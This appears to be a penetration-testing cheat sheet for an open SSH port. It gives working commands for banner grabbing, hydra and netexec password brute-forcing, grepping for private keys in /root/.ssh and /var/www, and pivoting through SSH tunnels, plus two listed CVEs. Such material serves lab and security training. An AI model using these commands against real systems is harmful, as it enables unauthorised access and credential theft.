# 🔐 Port 22 — SSH is Open

> SSH (Secure Shell) — remote administration. Usually your goal is to find valid credentials or keys.

---

## Step 1: Banner & Version
```bash
nmap -sC -sV -p22 <TARGET>
nc -nv <TARGET> 22
ssh root@<TARGET>   # Check banner
```

## Step 2: Brute Force
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://<TARGET> -t 4
netexec ssh <TARGET> -u users.txt -p passwords.txt
```

## Step 3: Try Found Credentials
```bash
ssh <USER>@<TARGET>
# If you found a private key:
chmod 600 id_rsa
ssh -i id_rsa <USER>@<TARGET>
```

## Step 4: SSH Key Hunting
Look for private keys in other services you've compromised:
```bash
# Common locations
/home/<USER>/.ssh/id_rsa
/root/.ssh/id_rsa
/home/<USER>/.ssh/authorized_keys
# In web app files/backups
grep -r "BEGIN RSA PRIVATE KEY" /var/www/
grep -r "BEGIN OPENSSH PRIVATE KEY" /var/www/
```

## Step 5: SSH Tunneling (Post-Exploitation)
Once you have SSH access, use it to pivot:
```bash
# SOCKS proxy
ssh -D 9050 <USER>@<TARGET>

# Local port forward (access internal service through target)
ssh -L 8080:<INTERNAL_IP>:80 <USER>@<TARGET>

# Remote port forward (expose your listener through target)
ssh -R 4444:localhost:4444 <USER>@<TARGET>
```

## Step 6: Known Vulnerabilities
| Version | Exploit |
|---------|---------|
| OpenSSH < 7.7 | Username enumeration (CVE-2018-15473) |
| libssh 0.6+ | Auth bypass (CVE-2018-10933) |

```bash
# Username enumeration
python3 ssh_user_enum.py <TARGET> -w users.txt
```
